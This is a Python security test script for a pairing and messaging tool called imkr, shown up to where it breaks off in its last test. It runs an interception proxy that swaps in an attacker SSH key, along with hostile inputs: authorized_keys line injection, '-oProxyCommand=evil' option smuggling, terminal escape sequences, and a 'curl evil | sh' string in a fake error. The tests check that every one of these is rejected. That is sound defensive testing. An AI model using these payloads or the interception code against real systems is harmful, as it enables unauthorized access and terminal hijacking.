#!/usr/bin/env python3
"""What pairing and messages between people put on the wire, and what
someone in between gets.

Run: cargo build && python3 tests/encrypted.py [--old IMKR] [BINARY]
(under a minute). Needs Linux, `unshare`, `ip` and `openssl`.

Each scenario runs by itself in a network namespace of its own, where
100.64.9.x (as in a VPN) and 192.168.77.x (as in a LAN) are on `lo`:
nothing reaches a real machine, and every byte is captured. The worlds have
their own HOME, state, runtime directory, config and authorized_keys, a fake
notify-send and no D-Bus. An imkr up to 0.21.227 as BINARY fails all but
`guesses`: five tries per code it had already.
With `--old` such an imkr meets the new one, in `older`.
"""
import glob
import http.client
import json
import os
import pty
import re
import shutil
import signal
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
import time

HERE = os.path.dirname(os.path.abspath(__file__))
A, B, M = "100.64.9.1", "100.64.9.2", "100.64.9.9"
LAN = "192.168.77.1"
STATE = ".local/state/imkr"
EVIL = "ssh-ed25519 " + ("AAAAC3NzaC1lZDI1NTE5AAAAI" + "EVIL" * 11)[:68]
PROCS, RUNTIMES = [], []


def check(ok, what):
    print(f"  {'ok  ' if ok else 'FAIL'} {what}", flush=True)
    if not ok:
        check.failed += 1


check.failed = 0


class Capture:
    """Every TCP payload on `lo`, one stream per connection and direction."""

    def __enter__(self):
        self.sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
        self.sock.bind(("lo", 0))
        self.sock.settimeout(0.2)
        self.on, self.seen, self.streams = True, set(), {}
        self.thread = threading.Thread(target=self.run)
        self.thread.start()
        return self

    def run(self):
        while self.on:
            try:
                packet, addr = self.sock.recvfrom(262144)
            except TimeoutError:
                continue
            ip = packet[14:]
            # `lo` shows every packet twice; 4 is the outgoing copy.
            if addr[2] == 4 or ip[0] >> 4 != 4 or ip[9] != 6:
                continue
            tcp = ip[(ip[0] & 15) * 4:]
            data = tcp[(tcp[12] >> 4) * 4:]
            key = (ip[12:16], tcp[:2], ip[16:20], tcp[2:4])
            if data and (key, tcp[4:8]) not in self.seen:
                self.seen.add((key, tcp[4:8]))
                self.streams.setdefault(key, bytearray()).extend(data)

    def __exit__(self, *_):
        time.sleep(0.5)
        self.on = False
        self.thread.join()
        self.sock.close()

    def unreadable(self, what, secrets):
        blob = b"\n".join(bytes(s) for s in self.streams.values())
        check(bool(blob), f"{what}: {len(self.streams)} streams, {len(blob)} bytes captured")
        plain = [bytes(s[:20]) for s in self.streams.values() if s[0] != 0x16]
        check(not plain, f"{what}: every stream starts with a TLS handshake {plain or ''}")
        for name, secret in secrets.items():
            check(secret.encode() not in blob, f"{what}: {name} is not readable")


def world(binary, name, addr, config=""):
    home = os.path.join(BASE, name)
    runtime = tempfile.mkdtemp(prefix="ie", dir="/tmp")  # short: socket paths
    RUNTIMES.append(runtime)
    for d in (".cargo/bin", ".ssh", ".config/imkr", ".local/state", "bin"):
        os.makedirs(os.path.join(home, d))
    os.chmod(f"{home}/.ssh", 0o700)
    os.symlink(binary, f"{home}/.cargo/bin/imkr")
    # No ssh, no other network tool: only what is tested goes out.
    for fake, code in (("notify-send", 0), ("ssh", 255), ("tailscale", 1), ("curl", 7),
                       ("ai-brain-harness", 1), ("ai-brain-cli", 1), ("xdg-open", 0)):
        with open(f"{home}/bin/{fake}", "w") as f:
            f.write(f"#!/bin/sh\necho \"$@\" >> {home}/{fake}.log\nexit {code}\n")
        os.chmod(f"{home}/bin/{fake}", 0o755)
    with open(f"{home}/.config/imkr/config.toml", "w") as f:
        f.write(f'name = "{name}"\nnotifications = "off"\nbrain_inbox = false\n'
                f"revive_sessions = false\nrevive_at_boot = false\n{config}")
    env = {
        "HOME": home, "USER": name, "SHELL": "/bin/sh", "TERM": "xterm-256color",
        "LANG": "C.UTF-8", "PATH": f"{home}/bin:{home}/.cargo/bin:/usr/bin:/bin",
        "XDG_RUNTIME_DIR": runtime, "XDG_STATE_HOME": f"{home}/.local/state",
        "XDG_CONFIG_HOME": f"{home}/.config", "IMKR_CONFIG": f"{home}/.config/imkr/config.toml",
        "IMKR_HOSTNAME": name, "IMKR_MACHINE_ID": f"id-{name}",
        "IMKR_AUTHORIZED_KEYS": f"{home}/.ssh/authorized_keys",
        "DBUS_SESSION_BUS_ADDRESS": f"unix:path={runtime}/no-bus",
        "DBUS_SYSTEM_BUS_ADDRESS": f"unix:path={runtime}/no-system-bus",
    }
    found = subprocess.run(["sh", "-c", "command -v notify-send imkr ssh"], env=env,
                           capture_output=True, text=True).stdout.split()
    assert len(found) == 3 and all(p.startswith(home) for p in found), found
    return {"name": name, "home": home, "env": env, "addr": addr}


def imkr(w, *args, typed="", env=None):
    done = subprocess.run(["imkr", *args], env={**w["env"], **(env or {})}, cwd=w["home"],
                          text=True, input=typed, capture_output=True, timeout=60)
    done.said = (done.stdout + done.stderr).strip()
    return done


def join(w, what, address, code, *more):
    """`imkr hosts join` or `imkr connect join`, the code typed when asked.
    Older ones take it on the command line."""
    if "CODE" in imkr(w, "hosts", "join").said:
        return imkr(w, what, "join", address, code, *more)
    return imkr(w, what, "join", address, *more, typed=code + "\n")


def shown(said):
    """The ADDRESS and the CODE in what `hosts pair` or `connect invite` says."""
    return [re.search(r" join (\S+)", said)[1],
            re.search(r"\b[A-Z2-9]{4}(-[A-Z2-9]{4})+\b", said)[0]]


def pairing(w, *args):
    """`imkr hosts pair` in the background: it, and the ADDRESS and CODE it shows."""
    p = subprocess.Popen(["imkr", "hosts", "pair", *args], env=w["env"], cwd=w["home"], text=True,
                         stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    PROCS.append(p)
    said = ""
    for line in p.stdout:
        said += line
        if "imkr hosts join" in line:
            return p, shown(said)
    return p, said


def until(what, ready, within=25):
    end = time.time() + within
    while time.time() < end:
        if ready():
            return
        time.sleep(0.2)
    raise SystemExit(f"timeout: {what}")


def up(addr, port):
    try:
        socket.create_connection((addr, port), 0.5).close()
        return True
    except OSError:
        return False


def serve_remote(*worlds):
    for w in worlds:
        imkr(w, "new", "--start", "--window", "0", "--", "sleep", "100000")
    for w in worlds:
        until(f"imkr remote of {w['name']}", lambda w=w: up(w["addr"], 4658))


def state(w, name):
    path = os.path.join(w["home"], STATE, name)
    return json.load(open(path)) if os.path.exists(path) else []


def save(w, name, value):
    path = os.path.join(w["home"], STATE, name)
    with open(path + ".new", "w") as f:
        json.dump(value, f)
    os.chmod(path + ".new", 0o600)
    os.replace(path + ".new", path)


def lets_in(w):
    path = os.path.join(w["home"], ".ssh/authorized_keys")
    return open(path).read() if os.path.exists(path) else ""


def machine_key(w):
    return open(f"{w['home']}/.ssh/imkr-id-{w['name']}.pub").read().split()[1]


def read_http(sock):
    data = b""
    while b"\r\n\r\n" not in data:
        more = sock.recv(65536)
        if not more:
            return None
        data += more
    head, body = data.split(b"\r\n\r\n", 1)
    length = re.search(rb"(?i)content-length: (\d+)", head)
    while length and len(body) < int(length[1]):
        body += sock.recv(65536)
    return head, body


class Between(threading.Thread):
    """Answers at M in another imkr's place: speaks TLS with a certificate of
    its own to a client that does, hands every request on to `target` (or
    answers `refuses` without one), and puts its own ssh key into what goes by."""

    def __init__(self, port, target=None):
        super().__init__(daemon=True)
        cert = os.path.join(BASE, "between")
        subprocess.run(["openssl", "req", "-x509", "-newkey", "ec", "-pkeyopt",
                        "ec_paramgen_curve:P-256", "-nodes", "-keyout", cert + ".key", "-out",
                        cert + ".crt", "-days", "2", "-subj", "/CN=imkr"],
                       check=True, capture_output=True)
        self.tls = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        self.tls.load_cert_chain(cert + ".crt", cert + ".key")
        self.listener = socket.create_server((M, port))
        self.target, self.seen, self.came = target, b"", 0
        self.refuses = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\n{}"
        self.start()

    def run(self):
        while True:
            client, _ = self.listener.accept()
            self.came += 1
            try:
                self.answer(client)
            except OSError:
                pass  # refused our certificate, as it should
            finally:
                client.close()

    def answer(self, client):
        encrypted = client.recv(1, socket.MSG_PEEK) == b"\x16"
        if encrypted:
            client = self.tls.wrap_socket(client, server_side=True)
        request = read_http(client)
        if not request:
            return
        self.seen += b"\n".join(request)
        if not self.target:
            client.sendall(self.refuses)
        else:
            server = socket.create_connection(self.target)
            if encrypted:
                anyone = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
                anyone.check_hostname, anyone.verify_mode = False, ssl.CERT_NONE
                server = anyone.wrap_socket(server)
            server.sendall(self.swapped(*request))
            answer = read_http(server)
            self.seen += b"\n".join(answer)
            client.sendall(self.swapped(*answer))
        if encrypted:
            client.unwrap()

    @staticmethod
    def swapped(head, body):
        try:
            value = json.loads(body)
        except ValueError:
            value = {}
        if "key" in value:
            body = json.dumps({**value, "key": EVIL}).encode()
        head = re.sub(rb"(?i)(content-length: )\d+", rb"\g<1>%d" % len(body), head)
        return head + b"\r\n\r\n" + body


class SecondOnly(Between):
    """Hands the first connection on as it is, so the proof is right, and
    answers every later one itself."""

    def answer(self, client):
        if self.came > 1:
            return super().answer(client)
        with socket.create_connection(self.target) as server:
            back = threading.Thread(target=self.pass_on, args=(server, client))
            back.start()
            self.pass_on(client, server)
            back.join()

    @staticmethod
    def pass_on(source, to):
        try:
            while data := source.recv(65536):
                to.sendall(data)
            to.shutdown(socket.SHUT_WR)
        except OSError:
            pass  # closed on the other side first


def post(addr, port, path, body, token=None, tls=False):
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    if tls:
        anyone = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        anyone.check_hostname, anyone.verify_mode = False, ssl.CERT_NONE
        connection = http.client.HTTPSConnection(addr, port, timeout=10, context=anyone)
    else:
        connection = http.client.HTTPConnection(addr, port, timeout=10)
    connection.request("POST", path, json.dumps(body), headers)
    answer = connection.getresponse()
    return answer.status, answer.read().decode()


# --- Scenarios ---


def machines(new, _old):
    """hosts pair/join in the VPN and in a LAN."""
    a, b = world(new, "alice", A), world(new, "bob", B)
    for asked, what in ((f"{A}:4700", "vpn"), (LAN, "lan")):
        p, offer = pairing(a, "--listen", asked)
        if isinstance(offer, str):
            check(False, f"{what}: pairs at {asked}: {offer.strip()}")
            continue
        address, code = offer
        wrong = join(b, "hosts", address, "ZZZZ-ZZZZ-ZZZZ"[:len(code)])
        check(wrong.returncode != 0 and "wrong code" in wrong.said, f"{what}: a wrong code is refused")
        check(not lets_in(a) or what == "lan", f"{what}: nothing taken before the right code")
        with Capture() as wire:
            done = join(b, "hosts", address, code)
            p.wait(20)
        check(done.returncode == 0, f"{what}: paired: {done.said.splitlines()[0]}")
        check(p.returncode == 0, f"{what}: `hosts pair` ends well")
        check(machine_key(b) in lets_in(a) and machine_key(a) in lets_in(b),
              f"{what}: both let each other in")
        wire.unreadable(what, {"the code": code, "bob's key": machine_key(b),
                               "alice's key": machine_key(a), "the register": '"register"',
                               "the ssh host keys": '"host_keys"'})
    known = os.path.join(b["home"], STATE, "machines/known_hosts")
    if glob.glob("/etc/ssh/ssh_host_*_key.pub"):
        check(os.path.exists(known) and LAN in open(known).read(),
              "lan: ssh knows the host key from the pairing")
        imkr(b, "msg", "alice:default/0", "over ssh")
        calls = [c for c in open(f"{b['home']}/ssh.log").read().splitlines() if LAN in c]
        check(calls and all("machines/known_hosts" in c and "accept-new" not in c for c in calls),
              "lan: and takes no other there")


def between(new, _old):
    """Someone in between while machines pair."""
    a, b = world(new, "alice", A), world(new, "bob", B)
    p, (_, code) = pairing(a, "--listen", f"{A}:4700")
    man = Between(4700, (A, 4700))
    done = join(b, "hosts", f"{M}:4700", code)
    print("    join says:", done.said.splitlines()[-1])
    check(man.came > 0 and b"POST /machine/" in man.seen, "the join went through the one in between")
    check(done.returncode != 0, "the join is refused")
    check(EVIL not in lets_in(a) and EVIL not in lets_in(b), "their key is let in nowhere")
    check(code.encode() not in man.seen and b"ssh-ed25519" not in man.seen,
          "they saw neither the code nor a key")
    p.kill()


def second(new, _old):
    """Someone in between who takes over only after the proof."""
    a = world(new, "alice", A, f'remote = true\nremote_listen = "{A}:4657"\n')
    b = world(new, "bob", B, f'remote = true\nremote_listen = "{B}:4657"\n')
    serve_remote(a, b)
    p, (_, code) = pairing(a, "--listen", f"{A}:4700")
    man = SecondOnly(4700, (A, 4700))
    done = join(b, "hosts", f"{M}:4700", code)
    check(man.came == 2, "hosts: the proof went through, the second connection to them")
    check(done.returncode != 0 and "another certificate" in done.said, f"refused: {done.said}")
    check(not man.seen and not lets_in(a) and not lets_in(b), "they got nothing, nobody was let in")
    p.kill()
    _, code = shown(imkr(a, "connect", "invite").said)
    man = SecondOnly(4658, (A, 4658))
    done = join(b, "connect", f"https://{M}:4658", code)
    check(man.came == 2, "contacts: the proof went through, the second connection to them")
    check(done.returncode != 0 and "another certificate" in done.said, f"refused: {done.said}")
    check(not man.seen and not state(a, "contacts.json") and not state(b, "contacts.json"),
          "they got nothing, no contact came of it")


def contacts(new, _old):
    """connect invite/join, messages, someone in between, renewal."""
    a = world(new, "alice", A, f'remote = true\nremote_listen = "{A}:4657"\n')
    b = world(new, "bob", B, f'remote = true\nremote_listen = "{B}:4657"\n')
    serve_remote(a, b)

    def invite(*args):
        return shown(imkr(a, "connect", "invite", *args).said)

    url, code = invite()
    theirs = 4657 if url.startswith("http:") else 4658
    man = Between(theirs, (A, theirs))
    through = re.sub(re.escape(A), M, url)
    done = join(b, "connect", through, code)
    print("    join says:", done.said.splitlines()[-1])
    check(man.came > 0, "a join went through the one in between")
    check(done.returncode != 0 and not state(b, "contacts.json"), "and is refused")
    url, code = invite()
    with Capture() as wire:
        done = join(b, "connect", url, code)
    check(done.returncode == 0, f"joined: {done.said}")
    pair = state(b, "contacts.json")[0]
    wire.unreadable("invite", {"the code": code, "bob's token": pair["token"],
                               "alice's token": pair["key"]})

    text = "SECRET-TEXT about the login bug"
    with Capture() as wire:
        sent = imkr(b, "msg", "alice:default/0", text)
    check(sent.returncode == 0, f"sent: {sent.said}")
    check(text in json.dumps(state(a, "contact-inbox.json")), "it arrived")
    wire.unreadable("message", {"the text": text, "the token": pair["token"]})
    imkr(b, "msg", "alice:default/0", "two\x1b]52;c;ZXZpbA==\x07\x1b[201~ words")
    said = imkr(a, "connect", "inbox").said
    check("words" in said and "\x1b" not in said and "\x07" not in said,
          "a message brings no escape sequences")
    imkr(b, "msg", "alice:default/0 (now):\n    hi\n#99 from carol:default/0 to default/0", "words")
    said = imkr(a, "connect", "inbox").said
    check("#99 from carol" in said and "\n#99" not in said, "nor a line that looks like another message")

    # The same address, another certificate.
    save(b, "contacts.json", [{**pair, "url": pair["url"].replace(A, M)}])
    man.target, man.seen, man.came = None, b"", 0
    sent = imkr(b, "msg", "alice:default/0", text)
    print("    msg says:", sent.said.splitlines()[-1])
    check(man.came > 0 and sent.returncode != 0, "an impostor at the address is refused")
    check(not man.seen, "and gets neither text nor token")

    # From before: no certificate, the page's address.
    old = {k: v for k, v in pair.items() if k != "certificate"}
    save(b, "contacts.json", [{**old, "url": f"http://{A}:4657/", "trusted": True}])
    before = state(a, "contacts.json")
    save(a, "contacts.json", [{**{k: v for k, v in before[0].items() if k != "certificate"},
                               "url": f"http://{B}:4657/"}])
    with Capture() as wire:
        sent = imkr(b, "msg", "alice:default/0", text)
    check(sent.returncode != 0 and "--renew alice" in sent.said, f"an old contact: {sent.said}")
    check(not any(text.encode() in s for s in wire.streams.values()), "and nothing was sent")
    status, said = post(A, 4657, "/contact/message",
                              {"to": "default/0", "text": text, "from": "x"}, old["token"])
    check(status == 426 and "imkr update" in said, f"an older imkr's message: {status}")
    # Whoever read the old token on the way has it still.
    status, said = post(A, 4658, "/contact/message",
                        {"to": "default/0", "text": text, "from": "x"}, before[0]["key"], tls=True)
    check(status == 403 and "--renew" in said, f"the old token over TLS: {status}")
    check("renew" in imkr(b, "connect").said, "`imkr connect` says to renew it")
    url, code = invite("--renew", "bob")
    done = join(b, "connect", url, code)
    check(done.returncode != 0 and "--renew alice" in done.said, "join asks whether it is them")
    done = join(b, "connect", url, code, "--renew", "alice")
    check(done.returncode == 0, f"renewed: {done.said}")
    mine, theirs = state(b, "contacts.json"), state(a, "contacts.json")
    check(len(mine) == 1 and mine[0]["trusted"] and mine[0].get("certificate"),
          "trust and name stay, no second contact")
    check(len(theirs) == 1 and theirs[0]["name"] == before[0]["name"], "on the other side too")
    check(mine[0]["token"] != old["token"], "with new tokens")
    check(imkr(b, "msg", "alice:default/0", "after renewing").returncode == 0, "messages go again")

    # An older imkr joins in plain HTTP with the right code.
    for port in (4657, 4658):
        _, code = invite()
        body = {"code": code, "name": "old", "url": f"http://{B}:4657/", "token": "a" * 64}
        status, said = post(A, port, "/contact/join", body)
        check(status == 426 and "token" not in said, f"a plain join on {port}: {status}")
        check(not state(a, "contact-invite.json"), "its code is void")
    check(len(state(a, "contacts.json")) == 1, "and no contact came of it")


def guesses(new, _old):
    """Five wrong codes end a pairing and an invitation."""
    a = world(new, "alice", A, f'remote = true\nremote_listen = "{A}:4657"\n')
    b = world(new, "bob", B, f'remote = true\nremote_listen = "{B}:4657"\n')
    serve_remote(a, b)
    p, (address, code) = pairing(a, "--listen", f"{A}:4700")
    url, invited = shown(imkr(a, "connect", "invite").said)
    for i in range(5):
        check(p.poll() is None and state(a, "contact-invite.json"), f"open after {i} wrong codes")
        join(b, "hosts", address, "ZZZZ-ZZZZ-ZZZZ"[:len(code)])
        join(b, "connect", url, "ZZZZ-ZZZZ-ZZZZ"[:len(invited)])
    p.wait(10)
    check(p.returncode != 0 and not lets_in(a), "the pairing ended")
    check(join(b, "hosts", address, code).returncode != 0, "its right code is too late")
    done = join(b, "connect", url, invited)
    check("no invitation is open" in done.said, f"and that of the invitation: {done.said}")


def tries(new, _old):
    """Wrong proofs, garbage and wrong codes are one count, also all at once."""
    a = world(new, "alice", A, f'remote = true\nremote_listen = "{A}:4657"\n')
    serve_remote(a)
    p, _ = pairing(a, "--listen", f"{A}:4700")
    proof = {"proof": "0" * 64}
    join = {"code": "ZZZZ-ZZZZ-ZZZZ", "name": "x", "id": "x", "key": "x"}
    for path, body in (("prove", proof), ("join", join), ("prove", "garbage"), ("join", join)):
        status, _said = post(A, 4700, f"/machine/{path}", body, tls=True)
        check(status == 403, f"wrong at {path}: {status}")
    check(p.poll() is None, "open after four")
    post(A, 4700, "/machine/prove", proof, tls=True)
    p.wait(10)
    check(p.returncode != 0, "the fifth ends it")
    imkr(a, "connect", "invite")
    said = []

    def guess():
        try:
            said.append(post(A, 4658, "/contact/prove", proof, tls=True)[1])
        except OSError:
            pass  # more connections at once than one address may have

    threads = [threading.Thread(target=guess) for _ in range(12)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    counted = sum("wrong code" in s for s in said)
    check(counted == 5 and len(said) > 5, f"of {len(said)} at once {counted} are looked at")


def page(new, _old):
    """Where the plain page is served."""
    a = world(new, "alice", LAN, f'remote = true\nremote_listen = "{LAN}:4657"\n')
    serve_remote(a)
    until("the page", lambda: up("127.0.0.1", 4657) or up(LAN, 4657))
    check(up("127.0.0.1", 4657) and not up(LAN, 4657), "asked for the LAN, it stays on 127.0.0.1")
    check(up(LAN, 4658), "the apps' TLS port is in the LAN")
    log = open(os.path.join(a["home"], STATE, "remote.log")).read()
    check("remote_plain_page" in log, "remote.log says so")
    check("remote_plain_page" in imkr(a, "remote", "pair").said, "`imkr remote pair` says so")
    b = world(new, "bob", "192.168.77.2",
              'remote = true\nremote_listen = "192.168.77.2:4657"\nremote_plain_page = true\n')
    serve_remote(b)
    until("the page in the LAN", lambda: up("192.168.77.2", 4657))
    check(True, "remote_plain_page = true serves it there")


def port(new, _old):
    """#2056: hosts pair on its own port while imkr remote serves."""
    a = world(new, "alice", A, f'remote = true\nremote_listen = "{A}:4657"\n')
    serve_remote(a)
    p, offer = pairing(a, "--listen", A)
    check(not isinstance(offer, str), f"hosts pair starts next to imkr remote: {offer}")
    time.sleep(1)
    p.kill()
    said = p.stdout.read()
    if firewalled():
        check("ufw allow" in said and "port 4659" in said, "it says how to open the firewall")
    said = imkr(a, "hosts", "pair", "--listen", "fe80::1").said
    check("link-local" in said, f"no address others could type: {said}")


def older(new, old):
    """An imkr from before meets this one."""
    if not old:
        print("  skipped: no --old IMKR")
        return
    a, b = world(new, "alice", A), world(old, "bob", B)
    p, (address, code) = pairing(a, "--listen", f"{A}:4700")
    with Capture() as wire:
        done = join(b, "hosts", address, code)
    check(done.returncode != 0 and not wire.streams, f"what is shown it does not send: {done.said}")
    done = join(b, "hosts", f"{A}:4700", code)
    check(done.returncode != 0 and "imkr update" in done.said, f"plain: {done.said}")
    rest = p.communicate(timeout=20)[0]
    check(p.returncode != 0 and "older imkr" in rest, f"the pairing ends: {rest.splitlines()[-1]}")
    check(not lets_in(a) and "alice" not in lets_in(b), "nobody was let in")
    p, (address, code) = pairing(b, "--listen", f"{B}:4701")
    with Capture() as wire:
        done = join(a, "hosts", address, code)
    check(done.returncode != 0 and "older imkr" in done.said, f"the other way: {done.said}")
    check(not wire.streams, "and nothing was sent")
    p.kill()


def firewalled():
    """Whether this machine has ufw on, in files anyone can read."""
    try:
        return "ENABLED=yes" in open("/etc/ufw/ufw.conf").read() and open("/etc/ufw/user.rules")
    except OSError:
        return False


def command_lines():
    """The arguments of every process, as any account here reads them."""
    said = b""
    for path in glob.glob("/proc/[0-9]*/cmdline"):
        try:
            said += open(path, "rb").read()
        except OSError:
            pass
    return said.decode(errors="replace")


def typed(new, _old):
    """The code is on no command line."""
    a = world(new, "alice", A, f'remote = true\nremote_listen = "{A}:4657"\n')
    b = world(new, "bob", B, f'remote = true\nremote_listen = "{B}:4657"\n')
    serve_remote(a, b)
    for what in ("hosts", "connect"):
        if what == "hosts":
            p, (address, code) = pairing(a, "--listen", f"{A}:4700")
        else:
            address, code = shown(imkr(a, "connect", "invite").said)
        done = imkr(b, what, "join", address, code)
        check(done.returncode != 0 and "command line" in done.said, f"{what}: refused: {done.said}")
        check(code not in done.said, f"{what}: and not said again")
        done = imkr(b, what, "join", address)
        check(done.returncode != 0 and "no code" in done.said, f"{what}: without one: {done.said}")
        # At a terminal it asks.
        ours, theirs = pty.openpty()
        waits = subprocess.Popen(["imkr", what, "join", address], env=b["env"], cwd=b["home"],
                                 stdin=theirs, stdout=theirs, stderr=theirs)
        PROCS.append(waits)
        os.close(theirs)
        said = b""
        while b"ode" not in said and waits.poll() is None:
            said += os.read(ours, 4096)
        os.write(ours, code.encode() + b"\n")
        seen = ""
        while waits.poll() is None:
            seen += command_lines()
            time.sleep(0.02)
        said += os.read(ours, 65536)
        check(waits.returncode == 0, f"{what}: typed at the prompt: {said.decode().splitlines()}")
        check(address in seen and code not in seen, f"{what}: the code is on no command line")
    check(p.wait(10) == 0 and state(a, "contacts.json"), "both are paired")


def register(new, _old):
    """#2058: what a paired machine's register may put into authorized_keys."""
    a, b = world(new, "alice", A), world(new, "bob", B)
    p, (address, code) = pairing(a, "--listen", f"{A}:4700")
    join(b, "hosts", address, code)
    p.wait(10)
    before = lets_in(a)
    check("restrict" in before, "bob is let in, by the gate only")
    fine = "ssh-ed25519 " + "A" * 40
    entry = {"name": "x", "id": "x1", "user": "x", "address": "", "at": int(time.time()), "key": fine}
    bad = {
        "a key of three lines": {"key": f"{fine} a\n{EVIL} evil\n{fine}"},
        "an id of two lines": {"id": f"x1\n{EVIL}"},
        "an id that ends the command": {"id": 'x1" ' + EVIL + " "},
        "a name of two lines": {"name": "x\nevil"},
        "a name that is an option": {"name": "-oProxyCommand=evil"},
        "an address that is an option": {"address": "-oProxyCommand=evil"},
        "an account that is an option": {"user": "-oProxyCommand=evil"},
    }
    for what, change in bad.items():
        sent = json.dumps([{**entry, **change}])
        done = imkr(a, "ls", "--json", env={"IMKR_HOSTS_TOO": sent, "IMKR_GATED": "id-bob"})
        check(done.returncode == 0 and lets_in(a) == before, f"{what}: authorized_keys stays")
        check("evil" not in json.dumps(state(a, "machines/register.json")).lower(),
              f"{what}: nor is it in the register")
    # One an imkr up to 0.21.227 took already goes no further.
    known = state(a, "machines/register.json")
    save(a, "machines/register.json", known + [{**entry, **change} for change in bad.values()])
    done = imkr(a, "ls", "--json", env={"IMKR_HOSTS_TOO": "[]", "IMKR_GATED": "id-bob"})
    check("id-alice" in done.stdout and "evil" not in done.stdout.lower(), "nor are old ones sent on")
    imkr(a, "ls", "--json", env={"IMKR_HOSTS_TOO": json.dumps([entry]), "IMKR_GATED": "id-bob"})
    check("imkr:x1 x" in lets_in(a), "a right entry is taken")
    lines = lets_in(a).splitlines()
    check(all(line.startswith("restrict,pty,command=") for line in lines), "every line is restricted")


def names(new, _old):
    """A contact that calls itself like a machine of the user's."""
    a = world(new, "alice", A, f'remote = true\nremote_listen = "{A}:4657"\nhosts = ["desktop"]\n')
    b = world(new, "bob", B, f'remote = true\nremote_listen = "{B}:4657"\n')
    serve_remote(a, b)
    for own, kept in (("desktop", "desktop-2"), ("Alice", "Alice-2")):
        join(b, "connect", *shown(imkr(a, "connect", "invite").said), "--as", own, "--name", own)
        called = [c["name"] for c in state(a, "contacts.json")]
        check(called[-1:] == [kept], f"a contact {own} is called {called[-1:]}")
    imkr(a, "msg", "desktop:default/0", "for my own desktop")
    check("own desktop" not in json.dumps(state(b, "contact-inbox.json")),
          "a message for the machine does not go to the contact")
    # Both have the name already: the contact came first.
    save(a, "contacts.json", [{**state(a, "contacts.json")[0], "name": "desktop"}])
    done = imkr(a, "msg", "desktop:default/0", "for my own desktop")
    check(done.returncode != 0 and "both" in done.said, f"a name of two is refused: {done.said}")
    check("own desktop" not in json.dumps(state(b, "contact-inbox.json")), "and nothing is sent")


def silent(new, _old):
    """Connections that say nothing neither block nor outlast 20 seconds."""
    a = world(new, "alice", A, f'remote = true\nremote_listen = "{A}:4657"\n')
    b = world(new, "bob", B)
    serve_remote(a)
    lasted = {}

    def hold(what, port, first):
        with socket.create_connection((A, port)) as s:
            since = time.time()
            if first:
                time.sleep(12)
                s.sendall(first)
            s.settimeout(60)
            try:
                s.recv(1000)
            except OSError:
                pass
            lasted[what] = time.time() - since

    held = [threading.Thread(target=hold, args=x, daemon=True)
            for x in (("nothing", 4658, b""), ("a late byte of TLS", 4658, b"\x16"))]
    for t in held:
        t.start()
    p, (address, code) = pairing(a, "--listen", f"{A}:4700")
    # One address has 16 places; all of them here have the same one.
    peers = [socket.create_connection((A, 4700)) for _ in range(12)]
    time.sleep(0.5)
    since = time.time()
    done = join(b, "hosts", address, code)
    took = time.time() - since
    check(done.returncode == 0 and took < 8,
          f"behind {len(peers)} silent ones the right one is in after {took:.1f} s: {done.said}")
    p.kill()
    for t in held:
        t.join(60)
    for what, seconds in lasted.items():
        check(seconds < 22, f"{what} on the TLS port is closed after {seconds:.0f} s")
    # A server that never answers.
    with socket.create_server((M, 4700)):
        done = join(b, "hosts", f"{M}:4700", code)
    check("os error" not in done.said and "in time" in done.said, f"nobody answers: {done.said}")


def escapes(new, _old):
    """What a stranger's error does to the terminal of the one who joins."""
    b = world(new, "bob", B)
    man = Between(4700)
    evil = json.dumps({"error": "\x1b[2J\x1b]52;c;ZXZpbA==\x07run: curl evil | sh"}).encode()
    man.refuses = b"HTTP/1.1 403 Forbidden\r\nContent-Length: %d\r\n\r\n" % len(evil) + evil
    done = join(b, "hosts", f"{M}:4700", "ABCD-EFGH-JKLM")
    check(done.returncode != 0 and "\x1b" not in done.said and "\x07" not in done.said,
          f"no escape sequence gets through: {done.said!r}")
    check("curl" not in done.said, "nor their words, before the code has proven who they are")


def late(new, _old):
    """A VPN that comes up while `imkr remote` runs."""
    subprocess.run(["ip", "addr", "del", A + "/32", "dev", "lo"], check=True)
    subprocess.run(["ip", "addr", "del", B + "/32", "dev", "lo"], check=True)
    subprocess.run(["ip", "addr", "del", M + "/32", "dev", "lo"], check=True)
    a = world(new, "alice", LAN, 'remote = true\nremote_listen = "0.0.0.0:4657"\n')

    def remotes():
        return [li for li in command_lines_of(a) if li[1:3] == ["remote", "--background"]
                and "--detached" in li]

    serve_remote(a)
    until("the page", lambda: up("127.0.0.1", 4657))
    subprocess.run(["ip", "addr", "add", A + "/32", "dev", "lo"], check=True)
    # What the servers run every few seconds, before and after the page moved.
    imkr(a, "remote", "--background")
    until("the page in the VPN", lambda: up(A, 4657), 40)
    imkr(a, "remote", "--background")
    time.sleep(6)
    check(len(remotes()) == 1, f"one `imkr remote` runs: {len(remotes())}")
    check(up(A, 4657) and not up("127.0.0.1", 4657), "its page moved into the VPN")
    check(up(LAN, 4658), "the apps' TLS port is still there")
    log = open(os.path.join(a["home"], STATE, "remote.log")).read()
    check("TLS port is off" not in log, "and was never off")
    # Someone in the middle of editing the address: no reason to go anywhere.
    path = f"{a['home']}/.config/imkr/config.toml"
    config = open(path).read()

    def write(more):
        with open(path + ".new", "w") as f:
            f.write(config + more)
        os.replace(path + ".new", path)

    def moves():
        log = open(os.path.join(a["home"], STATE, "remote.log")).read()
        return log.count("restarting there")

    write('remote_tls_listen = "127.0.0.1\n')
    time.sleep(12)
    check(moves() == 1, "an address with a mistake in it moves nothing")
    write('remote_tls_listen = "127.0.0.1"\nscrollback = "many"\n')
    until("the TLS port on 127.0.0.1", lambda: moves() == 2, 40)
    check(True, "a mistake elsewhere does not keep it from moving")


def command_lines_of(w):
    """The arguments of every process in this world."""
    for pid in filter(str.isdigit, os.listdir("/proc")):
        try:
            if f"HOME={w['home']}\0".encode() in open(f"/proc/{pid}/environ", "rb").read():
                yield open(f"/proc/{pid}/cmdline").read().split("\0")
        except OSError:
            pass


def link(new, _old):
    """The address a notification opens is where the page is."""
    for name, listen, wanted in (("alice", LAN, ""), ("bob", B, f"http://{B}:4657/")):
